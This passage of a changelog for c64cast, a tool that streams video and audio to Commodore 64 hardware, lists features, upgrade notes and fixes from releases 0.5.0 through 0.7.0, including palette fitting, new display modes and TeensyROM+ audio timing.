- **Log lines no longer show a video or audio link's signature.** Several lines
  printed the link's query string, which on a YouTube or private link can hold
  its access token, and a stream that failed to open or stopped part way printed
  the whole link.

## [0.7.0] - 2026-12-08

### Highlights

- **Video and slideshows get colors fitted to what they show, without a
  setting.** On an Ultimate 64, a C64 Ultimate or a VIC-II Kawari that can
  change its colors, c64cast now picks the sixteen that suit each shot or slide.

- **`display = "dmcm"` plays smoother 160×200 video on any C64.** On a
  TeensyROM+ with sound it runs at 20 frames a second where `mhires` runs at
  10, and it never tears. Its colors are coarser than `mhires`.

- **A VIC-II Kawari can put any of sixteen colors at every pixel.**
  `display = "kawari160"` is for video and `"kawari320"` for slideshows at full
  320×200 resolution. Both need a TeensyROM+ connection.

- **A Kawari's S-Video and composite outputs now show the right colors.** They
  get the colors c64cast picks, as HDMI already did.

- **A video can stop after a set time.** Give its scene a `duration_s`, or use
  `-t` in quick playback. A video with no audio track also plays through now,
  instead of staying on its first frame.

- **The web console's Settings editor is easier to trust.** It shows every
  number your config sets, the log bar no longer covers Save, and switching to
  a config that fails its check tells you why.

### Upgrade notes

- **Video and slideshow scenes now change the machine's colors by default.** To
  keep your machine's own colors, set `hardware_palette = "off"` under `[color]`
  in your config. Nothing changes if your config already sets
  `hardware_palette`, or on a machine whose colors c64cast cannot change.

### Added

- **`display = "dmcm"`: 160×200 video from multicolor characters, on any C64.**
  The 256 characters are redrawn for every frame, so a frame is 4 KB instead
  of the 10 KB `mhires` sends. On a TeensyROM+ with sound, video plays at 20
  frames a second where `mhires` plays at 10, and it never tears. Colors are
  coarser than `mhires`: three for the whole screen, plus one of the first
  eight in each cell. It works for video, webcam, generative, WLED and
  slideshow scenes, and `display = "random"` can pick it. Text overlays do not
  work on it.

- **`display = "kawari160"`: a 160×200 picture in which every pixel may be any
  of sixteen colors, on a C64 whose VIC-II is a Kawari.** The Kawari draws it
  from its own video memory, so there are no 8×8 cells limiting which colors
  sit together, and the sixteen are fitted to each shot of a video unless
  `hardware_palette = "off"`. Video runs at 14 to 20 frames a second with audio
  and never tears. It needs a TeensyROM+ connection and is only used when
  named: `display = "random"` and quick playback never pick it, and on any
  other machine the scene is skipped with the reason.

- **`display = "kawari320"`: a 320×200 picture in which every pixel may be any
  of sixteen colors, on a C64 whose VIC-II is a Kawari.** It is made for
  slideshows, where each slide gets sixteen colors of its own unless
  `hardware_palette = "off"`. Video works too, at 8 to 10 frames a second with
  audio, about half what `kawari160` manages. Like `kawari160` it needs a
  TeensyROM+ connection and is only used when named.

- **A video scene takes `duration_s`.** It plays until the video ends or for
  `duration_s` seconds, whichever is shorter; unset or 0 plays to the end, as
  before. The time counts from the first picture, and not while the video is
  frozen. `-t/--duration` in quick playback now applies to video files and
  URLs too.

### Changed

- **`[color].hardware_palette` now defaults to `"auto"` in config files, as it
  already did in quick playback.** Video and slideshow scenes on an Ultimate 64,
  a C64 Ultimate or a VIC-II Kawari that can change its colors now get sixteen
  colors fitted to what they show. A video is scanned before it starts, and one
  from a slow server gets a shorter scan. Scenes
  with overlays, `force_palette` or `flicker_tolerance` keep the machine's
  colors, and `hardware_palette = "off"` brings them back everywhere.

### Fixed

- **A scene keeps the `name` you gave it.** Video, slideshow and launcher scenes,
  and waveform scenes with several tunes, replaced it with the name of the file
  they picked, on the "UP NEXT" card, in the web console and in the log. A video
  from a URL with no `name` now keeps the page's title too, instead of a piece
  of the stream's address such as "Video: videoplayback". The WLED effect list
  shows a named pool of tunes by its name rather than "SID: random pool".

- **The console's Settings editor shows every number a config sets.** A decimal
  setting holding a whole number, such as `duration_s = 120.0` or a
  `pitch_mult_*` of 1.0, came up as an empty box, and one you typed emptied
  when you left it.

- **A refused switch in the console says why.** With a show already running,
  switching to a config that fails its check jumped to Live and showed nothing.
  You now stay where you are, with the reason in front of you, while the old
  show plays on. The Start button in the tab bar works the same way instead of
  moving you to Session, and a start that fails later shows its error on every
  screen rather than only on Session.

- **A value the Settings editor cannot read stays in its box.** Leaving a box
  you had emptied put the old number back while "needs a number" went on
  blocking the save, with Discard grayed out, and the block followed you to the
  next file you opened. The text now stays until you fix it or press Discard.

- **The console's log bar no longer covers the editor's Save button.** Most of
  the button sat under the bar at the bottom of the window, so a click on its
  middle opened the log. The page footer's links were covered too. Both now sit
  above the log, open or closed.

- **An upload in the console's Settings editor lands in the config it was started
  from.** Opening another config while the file was still uploading wrote the new
  `file` into that one instead, and dropped its unsaved edits.

- **A video with `hardware_palette` no longer waits out a 4 s limit before it
  starts.** The wait for the first shot's colors needed 2 s of decoded video,
  more than the DAC path reads ahead while the sound is held, more than either
  path does when the audio frames are very short (TrueHD), and more than a
  shorter video has. The colors are now fitted to the frames already read.

- **A video with DAC sound no longer drops a fraction of a second of it at the
  start.** Sound read while the first picture was being prepared could be
  thrown away, which left the rest ahead of the picture.

- A VIC-II Kawari's S-Video and composite output now shows the colors c64cast picks for each scene and shot, as its HDMI output already did. Before, those outputs kept the Kawari's own colors while the picture was drawn for different ones.

- **On a VIC-II Kawari, a slideshow's colors now change together with the
  picture.** With `hardware_palette` on, the old slide was shown in the next
  slide's colors for a moment before each change. This covers `kawari160` and
  the double-buffered bitmap modes.

- **A video's last shot now gets its own colors when it is shorter than two
  seconds.** With `hardware_palette` on and sampler audio, it played in the
  colors of the shot before it.

- **A video whose picture starts slightly after its sound no longer begins 1 s
  late.** The sound waited for the first picture, and the picture for the sound.

- **An upload to the web console could be dropped just as c64cast went back to
  reading it.** After a pause of ten seconds or more, the sender had only what
  was left of the idle timeout to send more.

- **A video with no audio track plays through with audio on.** It stayed on its
  first frame and never ended, so the playlist never moved on.

## [0.6.2] - 2026-12-05

### Highlights

- **Restarting c64cast right after a run on a TeensyROM+ keeps everything
  working.** A run started within a second or two of the last one no longer
  loses physical-keyboard control, the PAL/NTSC setting or the Kawari's colors.

### Fixed

- **A TeensyROM+ run started right after another no longer loses the keyboard
  and the Kawari's colors.** The TR menu announces the SID it loads after a
  reset, and a run that began within a second or two of the previous run's
  closing reset could read that announcement as a reply. It then assumed
  firmware without memory reads: no physical-keyboard control, NTSC timing on
  a PAL machine, and the stock palette instead of the Kawari's. c64cast now
  ignores the announcement.

## [0.6.1] - 2026-12-05

### Highlights

- **Video no longer stays gray after a shot's colors fail to load.** On a
  Kawari or an Ultimate with `hardware_palette = "source"`, a shot palette that
  failed to load partway through a video used to leave that shot's colors on
  the machine for the rest of the run, which could turn the rest of a film
  mostly gray. The machine's own palette now goes back on.

- **A TeensyROM+ on Ethernet rides out network stalls.** A stall of a couple
  of seconds no longer leaves the link answering the wrong commands, which
  could pause, skip or change the palette mode as if SHIFT, C= or CTRL had been
  pressed. Playback picks up again within seconds, with sound and picture still
  in step.

### Fixed

- When a shot's palette push failed partway through a video (for example over a stalled link), c64cast stopped pushing palettes but left the last shot's colors on the Ultimate or Kawari. The rest of the video was then drawn for the machine's own palette and shown through that shot's. It now puts the machine's own palette back when it stops pushing, and says so if that fails too.

- **A TeensyROM+ on Ethernet no longer gets out of step after a network stall.**
  When the network held the link for more than about two seconds, the replies it
  had held arrived after c64cast had stopped waiting for them and were read as
  the answers to later commands. The keyboard poller could then see SHIFT, C= or
  CTRL held down that nobody pressed, and cycle the picture's color style (into
  grayscale and back), pause the show or skip a scene. c64cast now opens a new
  connection when a command's reply does not come, so a late reply can no longer
  be read as another command's.
  The keyboard poller also counts SHIFT, C= or CTRL as pressed only when two
  polls in a row see it while the link is healthy, so a press now has to last
  0.1 to 0.2 s.

## [0.6.0] - 2026-11-28

### Highlights


- **Pictures and video are no longer squeezed.** Sources used to be cropped
  as if a C64 pixel were square, so a 4:3 picture came out narrow, most of all
  on NTSC. The crop now follows the shape the screen is actually seen at, for
  composite NTSC, HDMI or PAL, and `[hardware].pixel_aspect` picks by hand
  when it guesses wrong.

- **Each shot of a video gets its own colors, on an Ultimate or a Kawari.**
  With `hardware_palette = "source"`, each shot gets 16 colors fitted to it,
  changed on its first frame, and a color that comes in mid-shot gets its own
  entry. Faces and warm scenes no longer bend toward one palette for the whole
  film. It works on an Ultimate 64 or C64 Ultimate, and now on a VIC-II Kawari
  with a configurable RGB palette: shot by shot behind a TeensyROM+ on Kawari
  firmware 1.16 or newer, one fitted palette per video elsewhere. Nothing is
  ever saved to the Kawari's EEPROM.

- **Quick playback shows the best colors the machine can.** `c64cast clip.mp4`
  now fits the machine's own 16 colors to each video and picture, wherever
  c64cast can set them: an Ultimate on current firmware or a Kawari. It plays
  as before everywhere else.

- **Videos can be letterboxed, stretched, or shown as 14:9.** Video scenes
  take `aspect_mode`, as slideshows do, and the new `hybrid` mode shows a 16:9
  film on a 4:3 screen as broadcast 14:9, losing about 6% off each side
  instead of a quarter of its width.

- **Smoother, steadier bitmap video on a TeensyROM+.** Hires and multicolor
  video staged through the REU no longer loses its sound or drops to the READY
  prompt mid-playback, and it now holds the full frame rate with 12 kHz audio
  instead of 10 kHz.

### Upgrade notes


- **To get the old crop back,** set `[hardware].pixel_aspect = "square"`.

- **To get the old mcm and mhires look back,** set
  `auto_fit_white_level = 255` and `hue_corrections_replace_defaults = true`
  under `[color]`.

- **To let flat areas of mhires video change color as freely as before,** set
  `[color].flat_stickiness = false`.

### Added

- **Two `[color]` settings for footage that washes out.**
  `auto_fit_white_level` leaves headroom above a video's or picture's brightest
  highlights instead of stretching them to full white, and `gray_penalty` sets
  how strongly mhires and mcm keep near-gray pixels off the five grays.

- **`[color].hardware_palette` now works on a C64 whose VIC-II is a Kawari
  with a configurable RGB palette.** Video and slideshow scenes push their own
  16 colors to it, and its own palette comes back at exit. Nothing is ever
  saved to the Kawari's EEPROM. A Kawari keeps its palette through a reset, so
  a run that ends early leaves its colors on the machine; the next run notices
  and puts the Kawari's own palette back first. A hires mode an earlier
  program left on is turned off at startup. Behind a TeensyROM+, on Kawari
  firmware 1.16 or newer, each shot of a video gets its own colors, as on an
  Ultimate 64, and they change with the shot's first frame, in the same
  commit as the picture, in a double-buffered bitmap display mode; behind an
  Ultimate II+, in other display modes, or on older firmware, a video keeps
  one palette.

- **`c64cast --list-dac-calibrations` lists the DAC calibrations stored on
  this computer.** Each row gives the name to pass to
  `--dac-calibration-profile` (a profile name, or a device-keyed file such as
  `tr-…` or `ultimate-…`), the backend that measured it, when, and each SID
  socket it covers with the chip detected there. It needs no config file and
  no hardware.

- **A MIDI XY pad can drive a mouse in a program a launcher scene runs.** Two
  new `[midi_control]` actions reach the mouse a C64 Ultimate on firmware
  1.2.1 or newer drives on control port 1: `mouse_move` takes one axis of an
  XY pad (`axis = "x"` or `"y"`, with optional `scale` and `invert`) and moves
  the pointer like a trackpad, by how far the finger moved, without flinging
  it when the finger lifts and lands elsewhere; `mouse_button` holds `left`,
  `right` or `middle` while a pad is down. A `joystick` mapping on port 1 next
  to a mouse action is refused at load, since both would drive port 1.

- **A video's hardware palette now follows its shots.** With
  `[color].hardware_palette = "source"`, each shot gets its own 16 colors,
  fitted to up to its first two seconds and changed on its first frame, and a
  dissolve that drifts away from them gets a new set. Faces and warm scenes no
  longer bend toward one palette for the whole video. Set
  `[color].hardware_palette_shots = false` for one palette per video.

- **Video scenes take `aspect_mode`, and a new `hybrid` mode joins it.** A
  video can now be letterboxed (`fit`) or stretched (`stretch`) instead of
  always cropped to fill, the same as a slideshow. `hybrid`, for both, crops a
  source halfway to the screen's shape and letterboxes the rest: a 16:9 film on
  a 4:3 screen shows as the broadcast 14:9, losing about 6% off each side
  instead of a quarter of its width. The bars are
  added after the color statistics are read, so `auto_fit`, the per-shot fit
  and the forced and hardware palettes see only the picture.

### Changed

- **Reference tables are in alphabetical order.** The generators, effects,
  scene keys, overlay parameters, live-tune targets, example configurations
  and command-line flags (within each group) in the Programmer's Reference
  Guide and the Performance Card are listed alphabetically, as are the
  configuration sections, commands, overlays and console routes in the
  User's Guide and the reference chapters.

- **The docs and `--describe` now say which features a C64 Ultimate on firmware
  1.2.1 supports.** A C64 Ultimate running 1.2.1 answered c64cast's check for
  each one: the live palette read (`host_palette = "auto"`),
  `hardware_palette = "source"`, `Vol Master`, the open-menu check, the
  `[midi_control]` `joystick` action and the idle close of the DMA connection. Each of these used to be
  documented as needing an Ultimate 64 on 3.15 or 3.15a. Bus Operation Mode's
  `Compatibility` value is also listed for the C64 Ultimate on 1.2.1. Nothing
  changes at runtime, because c64cast already detected these features by
  asking the machine.

- **mcm and mhires video keeps some headroom below white, and bright gold
  lands on yellow.** Left unset, `[color].auto_fit_white_level` is now 220 on
  mcm and mhires, so a lit wall or sky no longer clips to white or cyan;
  petscii keeps 255, since its glyphs thin out under headroom. A new built-in
  hue band lifts bright, saturated gold and amber, such as a light-cycle trail,
  onto yellow or orange instead of brown on all three modes;
  `hue_corrections_replace_defaults = true` drops it. To get the earlier look
  back, set `auto_fit_white_level = 255` and
  `hue_corrections_replace_defaults = true` under `[color]`, or under one
  scene's `[scenes.color]`.

- **Video and slideshows on a palette fitted to the source keep their own
  colors.** With `hardware_palette = "source"` or `"auto"`, the boosts meant
  for the machine's stock palette are left out: the saturation lift, the
  default `channel_boost` and the built-in gold band. Faces stay skin-toned
  instead of orange, and grays stay gray. A `channel_boost` or
  `hue_corrections` set in `[color]` still applies.

- **mhires video shimmers less on flat areas.** Grain on a wall or a sky that
  sits between two palette colors no longer churns into pools of shifting
  color: a pixel on a flat area now keeps its color up to four times as firmly
  as one on an edge, so edges still follow motion. A slow fade across a flat
  area can trail the source for a second or two. The new
  `[color].flat_stickiness` setting, on by default, turns it off.

- **Quick playback shows the best colors the machine can.** `c64cast clip.mp4`
  now fits the machine's own 16 colors to each video and picture, on an
  Ultimate 64 on firmware 3.15a or newer, a C64 Ultimate on 1.2.1 or newer, or
  a VIC-II Kawari with a configurable RGB palette, and plays as before
  everywhere else. It uses the new
  `[color].hardware_palette = "auto"`, which does that without the warnings
  or refusals of `"source"`. A `[color]` table in your machine settings still
  decides.

- **mhires video isn't sharpened on a palette fitted to the source.** With
  `hardware_palette = "source"` or `"auto"`, `[color].sharpen = "auto"` now
  turns sharpening off while the fitted palette is showing, so thin bright
  lines such as a film's grid stay whole instead of breaking into dashes.
  Against the machine's own palette, video is still sharpened at 0.3. A
  number set for `sharpen` applies on both.

- **TeensyROM+ bitmap video plays 12 kHz audio when its frames are REU-staged.**
  A Hires or MultiHires video staged through the REU no longer drops its DAC
  audio to 10 kHz: its frames never go out in the slices that held it there,
  and it keeps the full frame rate at 12 kHz.

### Fixed

- **A `launcher` scene that started a `.crt` no longer leaves the cartridge
  running.** The reset at the end of the scene, and the reset when c64cast exits,
  restarted the cartridge instead of returning the Ultimate to BASIC, so the
  game came back after the show ended. That reset now reboots the machine,
  which takes the cartridge out.

- **A letterbox stays black under a hardware palette fitted to the
  source.** On a dark film the fitted palette held a near-black color, and the
  quantizer's bias against the grays chose it over black: the bars and the
  shadows came out dithered navy or brown. `[color].gray_penalty` is no longer
  applied while `hardware_palette` shows colors fitted to the source.

- **c64cast now notices when the C64's audio player has been overwritten.**
  A stray write over the player at `$C020` used to leave the audio silent
  while c64cast kept running and logged nothing. When the audio stops, the
  check for a crashed C64 now also compares the player's bytes, so the scene
  ends with an error and the machine is put back.

- **Video, pictures and the webcam are no longer drawn squeezed.** Each source
  was cropped to 320x200 as if a C64 pixel were square, so a 4:3 picture came
  out narrow, most of all on NTSC. The crop now follows the shape the screen is
  actually seen at: 1.2:1 for a real NTSC VIC-II on a 4:3 set, 4:3 for an NTSC
  Ultimate 64 over HDMI, and 1.5:1 for PAL. The new `[hardware].pixel_aspect`
  setting picks the output by hand (`composite`, `hdmi`, or `square` for the
  old crop) when the default guesses wrong, such as an Ultimate 64 watched over
  its analog output.

- **A face zooming in on a black background gets its own colors as it
  appears.** With `hardware_palette_shots`, a new palette is fitted when the
  picture drifts away from the current one, but the black around a small
  subject counted toward that drift and hid it: a face could stay gray until
  it filled the screen, then turn flesh-colored all at once. Near-black pixels
  no longer count.

- **A color that comes into a shot after it starts gets its own palette
  entry.** With `hardware_palette_shots`, a shot's palette is fitted to its
  first two seconds, and a refit waited for the whole picture to drift. A new
  color covering a small part of the frame never moved it far enough, so it
  fell to the nearest color the palette had, often a gray. A refit now also
  starts when part of the picture has no close color in the palette. A cut
  that comes just after such a refit takes over its start, so the palette
  isn't fitted to frames from both sides of the cut.

- **A slideshow in `aspect_mode = "fit"` no longer counts its black bars as
  part of the picture.** `auto_fit`, `force_palette` and
  `hardware_palette = "source"` read the letterboxed frame, so the bars pulled
  the fitted black point and saturation down and added black to the palette.
  They now read only the picture.

- **REU-staged bitmap video on a TeensyROM+ no longer kills the audio or
  drops the C64 to READY after a few minutes.** The TeensyROM+ can lose a
  C64 write to a REU register, and a frame copy aimed by a lost write ran
  past its video bank over the audio player. The C64 now reads each REU
  register back after writing it and writes it again until it holds. The
  buffered ASID player, which programs the REU the same way, does too.

- **On an Ultimate, a video shot's own colors no longer show up a frame or two
  early.** In a double-buffered bitmap display mode the palette now changes in
  the same commit that shows the shot's first frame, as it does on a Kawari,
  instead of recoloring the end of the previous shot and tearing one frame.
  The C64 now answers that change itself, which takes a little longer, so a
  shot there needs 1.5 s rather than 1.3 s to get its own colors.

## [0.5.2] - 2026-11-17

### Highlights

- **Shadows, faces and pale walls keep their own colors.** Dark scenes and
  shadowed skin no longer come out purple and light blue, and pale walls and
  concrete no longer turn purple, light red or light blue in bright shots.

- **YouTube URLs play again.** They no longer fail with "Requested format is
  not available", and `--doctor` says what is missing when they would.

- **Bitmap video on a TeensyROM+ goes through the REU.** With REU emulation
  on and firmware that supports it, `hires` and `mhires` video stages frames
  through the REU as it does on an Ultimate, cutting mhires traffic on the C64
  bus from about 290 KiB/s to about 1 KiB/s.

### Upgrade notes

- **To keep the old magenta-boosted look,** define the band yourself as a
  `[[color.hue_corrections]]` entry; the example config has it, commented out.
  `hue_corrections_replace_defaults` no longer does anything.

- **Reinstall to pick up the YouTube fix.** Run
  `uv tool install --force "c64cast[all]"` so the `yt` extra brings in
  yt-dlp's challenge solver, and have deno, Node.js, Bun or QuickJS installed
  for it to run with.

### Added

- **REU-staged bitmap video on the TeensyROM+.** Where the TeensyROM+ firmware
  supports WriteREU and REU emulation is on (Special IO set to an REU in the
  TeensyROM menu), `hires` and `mhires` scenes now stage frames through the REU
  bank-swap, as they do on an Ultimate. On mhires that cuts the video's DMA
  onto the C64 bus from about 290 KiB/s to about 1 KiB/s; the frames still
  cross the USB link, into the REU. Buffered ASID playback uses the same REU.
  Older firmware, or REU emulation left off, keeps host-DMA video as before.
  The character modes and the REU audio pump stay on host DMA on a TeensyROM+.

### Fixed

- **Dark scenes and faces in shadow no longer turn purple.** Color shaping
  used to snap every violet-to-pink pixel to magenta and nearly double its
  brightness before matching it to the 16 colors. On a real VIC-II, a VIC-II
  Kawari and the Ultimate 64 alike, that sent lilac-lit shadows and shadowed
  skin to light blue and purple instead of dark blue, brown and black. The band is no longer applied
  by default. To keep the old look, define it as a `[[color.hue_corrections]]`
  band: the example config shows it, commented out.
  `hue_corrections_replace_defaults` now has no effect, since there are no
  built-in bands to replace.

- **Pale walls and concrete no longer turn purple, light red or light blue.**
  With `auto_fit` on, the contrast stretch also strengthened the color of
  near-grays, and the auto-fit's saturation lift multiplied the display
  mode's own instead of standing in for it. Together they lifted pastels several
  times over in bright shots of a video with a dark opening. The stretch now acts
  on brightness alone, and the stronger of the two saturation lifts applies,
  not both.

- YouTube URLs no longer fail with "Requested format is not available": the
  `yt` extra now installs yt-dlp's JavaScript challenge solver (`yt-dlp-ejs`),
  and c64cast lets yt-dlp run it with deno, Node.js, Bun or QuickJS, whichever
  is installed. `--doctor` warns when the solver or a JavaScript runtime is
  missing. Reinstall with `uv tool install --force "c64cast[all]"` to pick it
  up.

## [0.5.1] - 2026-11-07

### Highlights

- **Video on a real C64 matches the colors the chip actually shows.** On a
  TeensyROM+ or Ultimate II+, `host_palette = "auto"` now uses Pepto's
  measured VIC-II palette instead of the brighter C64-Wiki table it used by
  mistake, and on a VIC-II Kawari it reads the palette the Kawari is driving.

- **More palettes to choose from.** `host_palette` now offers `colodore`,
  `community-colors`, `pepto-ntsc`, `pepto-palold` and `c64-wiki` (the old
  `pepto` look) alongside `pepto` and `u64`.

- **Bright areas of mhires video no longer stick on a nearby color.** With
  `motion_smoothing` on, a brightening white face could stay cyan for the rest
  of a shot on a palette whose colors sit close together; held colors now let
  go as the picture moves on.

### Upgrade notes

- **`host_palette = "pepto"` now means different colors.** A config that set
  it to keep the old look should say `host_palette = "c64-wiki"`.

### Added

- **A C64 with a VIC-II Kawari now gets its colors right automatically.**
  With `[hardware].host_palette = "auto"` on a TeensyROM+ or Ultimate II+,
  c64cast reads the RGB palette the Kawari is driving straight from its
  registers at startup, instead of assuming the classic VIC-II colors. The
  read leaves the Kawari's settings untouched. On a Kawari's composite output,
  set `host_palette = "pepto"`.

- **Five more `[hardware].host_palette` presets.** `pepto-ntsc`,
  `pepto-palold`, `colodore`, `community-colors` and `c64-wiki` join `pepto` and
  `u64`, each copied from the palette file VICE ships. A `.vpl` path still works
  for anything else.

### Changed

- **`pepto` is now Pepto's measured VIC-II palette, and a real C64 gets it.**
  The table c64cast called `pepto` was the brighter, more saturated one the
  C64-Wiki lists, about ΔE 25 from Pepto's measurement. `pepto` now holds
  Pepto's PAL measurement, and `host_palette = "auto"` uses it for a stock
  VIC-II, so video on a TeensyROM+ or Ultimate II+ picks colors against what the
  chip really shows. The old table is `c64-wiki`.

### Fixed

- **Bright areas of mhires video no longer stick on a near color on a real
  C64.** With the `c64-wiki` palette (called `pepto` before this release, and
  what `auto` chose for a real VIC-II, such as a TeensyROM+ host),
  `motion_smoothing` held pixels and bitmap codes on cyan as a white face
  brightened, until most of the face was cyan for the rest of the shot. A held
  color now gives way whenever the input moves well past it toward another
  palette color, so palettes whose entries sit close together release as
  quickly as the Ultimate 64's. Hires cells get the same release, which also
  frees a cell held on a solid color next to a close `flicker_tolerance` blend.

## [0.5.0] - 2026-11-06

### Highlights

- **On a TeensyROM+, DAC audio no longer drops samples while video streams,
  and bitmap video keeps its full frame rate.** On firmware that can time its
  memory writes around the sample player, c64cast now does that by default, so
  no write lands on top of a sample. In a blind listening test, people
  preferred this audio. A MultiHires video that used to sag to about 14 fps
  holds 20 fps.

- **Bitmap video with `$D418` DAC audio plays at the right speed.** A scene
  starts from the figure measured for your hardware, then follows how fast its
  audio is actually playing. Busy MultiHires video no longer runs about 10%
  slow, and still clips no longer run fast.

- **Color matches the palette your Ultimate 64 is actually showing, and can
  even choose a better one for each scene.** c64cast now reads the machine's
  live palette, so a custom `.vpl` no longer throws the colors off. New:
  `[color].hardware_palette = "source"` fits a set of 16 colors to each video
  or slideshow scene, which cuts color error to about a third, and puts your
  own palette back afterward. Both need Ultimate 64 firmware 3.15a or newer.

- **The show keeps going through a reset or a dead stream.** If the C64 is
  reset or the Ultimate restarts mid-scene, c64cast notices, restores its
  setup and starts the scene over, instead of leaving you on the BASIC
  screen. A video or audio URL whose server stops answering now ends its
  scene, and the playlist moves on.

- **New live-performance controls.** A PERF button on the `/perf` console (or
  a double-tap of an `osd.position` pad) stops anything from drawing text over
  the audience's screen. A MIDI pad can now hold a joystick direction or fire,
  so you can play a game the `launcher` scene started (Ultimate 64 firmware
  3.15 or newer).

- **A cleaner, steadier default picture.** Video has less dither texture by
  default. MultiHires video holds still on grainy flat areas, has crisper
  edges, and keeps dark amber and navy from turning green or gray. A video's
  color fit now adapts at each shot cut, so a dark opening no longer blows out
  the bright shots after it. For the old look, set these in `[color]`:
  `dither_strength = 0.5`, `motion_smoothing = 0.25`,
  `auto_fit_strength = 1.0`, `auto_fit_shots = false`,
  `dark_tone_taper = false`, `input_smoothing = 0` and `sharpen = 0`.

### Upgrade notes

- **If a mic scene goes silent with "no audio input device matched", fix
  `[audio].device` or `--audio-device`.** A device name that matches no
  input, or an index that is not an input, used to fall back to the system
  default input without saying much. On a laptop that is the built-in
  microphone, which then played the room through the C64. Now a webcam or
  blank scene logs an error and plays without sound, and a scene with
  `audio_source = "mic"` or `"listen"` logs it and is skipped. `-1` still asks
  for the default input.

- **If your c64cast runs on Python 3.11, reinstall it on a newer Python to
  get this release.** `uv tool upgrade c64cast` and `pipx upgrade c64cast`
  keep the interpreter the tool was installed with, so on 3.11 they report
  nothing to upgrade. Use `uv tool upgrade --python 3.12 c64cast` (uv fetches
  that Python if it is missing), or `pipx reinstall --python python3.12
  c64cast`.

- **If `--calibrate-dac` used to find your capture input on its own, it may
  now ask for `--audio-device`.** It finds the input through the HDMI capture
  device, which needs the `camera` extra (`c64cast[all]` includes it). If your
  C64's audio arrives on a line-in rather than a capture stick, pass that input
  with `--audio-device`.

- **On a TeensyROM+, delete `dac_bitmap_tempo_hires` and
  `dac_bitmap_tempo_mhires` from your `[audio]` section if they came from the
  example config.** The example used to set them to 0.89 and 0.88, and a value
  in your file still wins over what the connected hardware resolves to: 1.0 on
  firmware that locks its writes to the sample player (the default when the
  firmware can), 0.97 with `[teensyrom].dma_slicing = "on"`. Bitmap video with
  DAC audio would otherwise play about 10% fast. Keep them only if you
  measured them yourself.

- **Remove `sample_rate = 12000` from `[audio]` if you copied it from the
  example config.** The shipped example used to set it, and a set rate now
  holds for every scene, which keeps bitmap video on a TeensyROM+ at 12 kHz and
  its lower frame rate. Leave the key unset to get the per-scene default.

### Added

- **A PERF button on the `/perf` console — performance mode.** While the C64 is in
  front of an audience, nothing should draw text over it, but a scrub, a knob
  sweep or a loop mark each post an OSD line. That readout is wanted while
  live-tuning at the desk, so it cannot be a static setting; PERF turns it off
  for the whole run and back on again. It silences every poster — live-tune,
  effect bypass, and the transport engine's `PAUSED` / `SEEK` / `LOOP A` /
  `REC ●` — and it survives a scene change. A double-tap of an `osd.position`
  pad now turns the same mode on, so the two are one control reachable from
  either surface. Turning it off restores whatever `[midi_control].osd` asked
  for rather than assuming "on", and posts nothing itself — a `PERF OFF` flash
  would be the confirmation-of-a-keypress this release took off that screen
  everywhere else. It ships on the `/perf` page; the Svelte console and the
  MIDI surface do not have the control yet, though `performance_mode` already
  rides every state frame for them to read.

- **A search box on the documentation site.** Every page at
  <https://kfox.github.io/c64cast/> now carries a search field in the header
  that matches against every book chapter and standalone doc, ranking a title
  hit over a body hit, and jumps straight to the page on Enter or a click.
  It is client-side against a JSON index `scripts/build_site.py` writes at
  build time — no server, no third-party search service, no page reload.
  Press `/` anywhere on the site to focus it.

- **A TeensyROM+ whose firmware can lock its DMA writes to the `$D418` sample
  player plays DAC audio without losing a sample while it streams video.** Each
  write goes out in slices that start right after the player stores a sample
  and end before its next one, so no write ever holds the 6510 across a
  sample. In a blind listen to a music video, the locked audio was picked over
  unsliced audio, which still wobbles audibly. Bitmap video with DAC audio now
  plays in real time, and short-lived frames are kept as well as before. This
  is `[teensyrom].dma_slicing = "auto"`, the new default; on firmware without
  the lock, writes stay unsliced as before (`"locked"` warns then). `"on"`
  slices without the lock at `dma_slice_bytes` / `dma_slice_gap_us` (TR+ v0.9
  or later): it loses fewer samples than unsliced writes, but drops some
  short-lived bitmap frames. Writes stay unsliced when no sample player is
  running, and a regular TeensyROM never slices.

- **A warning when a tune's INIT does not finish running on the host
  emulator.** The scope and the reactive visuals are both drawn from a
  host-side 6502 running the same tune the SID chip plays, and a tune whose
  INIT is slow enough to hit the emulator's bound (a fat depacker, say) leaves
  that emulator holding only part of the register state the tune sets up. The
  tune still plays — the audio comes from the real chip — but the picture can
  disagree with it, and until now nothing said so unless you were running with
  `-v`. The line says which of the three things stopped the INIT, and notes
  that the detected PLAY rate may be affected too, since it is measured the
  same way. A tune picked from a pool is only reported on once it is the one
  being played, and a subtune is reported on once however many times you cue
  it.

- **c64cast tells you when the Ultimate menu is open.** An open menu takes the
  keyboard and hides some or all of what c64cast draws, with nothing on the
  host side to say why. `--doctor` now reports it as a warning (`-v` logs the
  text the menu is showing), and a run warns once at startup if the menu is
  still open after its reset. The reset closes the menu in the default
  "Freeze" interface but not in "Overlay on HDMI". This needs Ultimate
  firmware **3.15** or newer. On older firmware, including C64 Ultimate
  1.1.0, the check is skipped with one log line saying so.

- **`[color].hardware_palette = "source"` re-chooses an Ultimate 64's own 16
  colors for each video and slideshow scene.** The palette is fitted to the
  scene's content (black, white and the three grays stay the machine's),
  pushed over the Command Interface before the scene paints, and the whole
  color pipeline aims at it; per-pixel color error over the bundled pictures
  falls to about a third. The machine's palette, a custom `.vpl` included, is
  put back before the next scene that does not use the setting and at exit, and
  pushed again after every reset c64cast issues. Needs Ultimate 64 firmware
  3.15a or newer; a C64 Ultimate on 1.1.0, older firmware and other machines skip it
  with a warning. Off by default, and refused alongside `force_palette` or
  `flicker_tolerance`.

- **`host_palette = "auto"` now asks an Ultimate 64 which 16 colors it is actually
  driving**, instead of assuming the built-in table. Every color decision in
  the pipeline is a distance measured against that table, so a machine running
  a custom `.vpl` palette was being quantized against the wrong 16 — a wrong
  table does not tint the picture, it changes which color each pixel becomes.
  The read goes over the Ultimate Command Interface, costs one round of
  register polling at startup, and uploads no 6502 code. It needs Ultimate 64
  firmware **3.15a** or newer, which added runtime palette control to the Command
  Interface. Anything that cannot answer — older firmware, a failed read —
  falls back to the built-in table exactly as before, including the existing
  warning that names the loaded `.vpl`.

- **`[color].sharpen` crisps mhires video.** Edges are sharpened before
  quantizing, and flat areas are left alone so their grain stays steady.
  `"auto"` (default) sharpens video scenes at 0.3 and leaves webcam,
  generative and slideshow scenes alone; set a number from 0 to 1 to choose
  the strength, or `0` to turn it off.

- **`[color].input_smoothing` steadies grain on still areas of mhires video.**
  Before quantizing, each pixel that has barely moved is blended with its own
  recent history, so film grain on a flat wall stops flipping pixels between
  two palette colors; pixels that move take the new frame, so motion is not
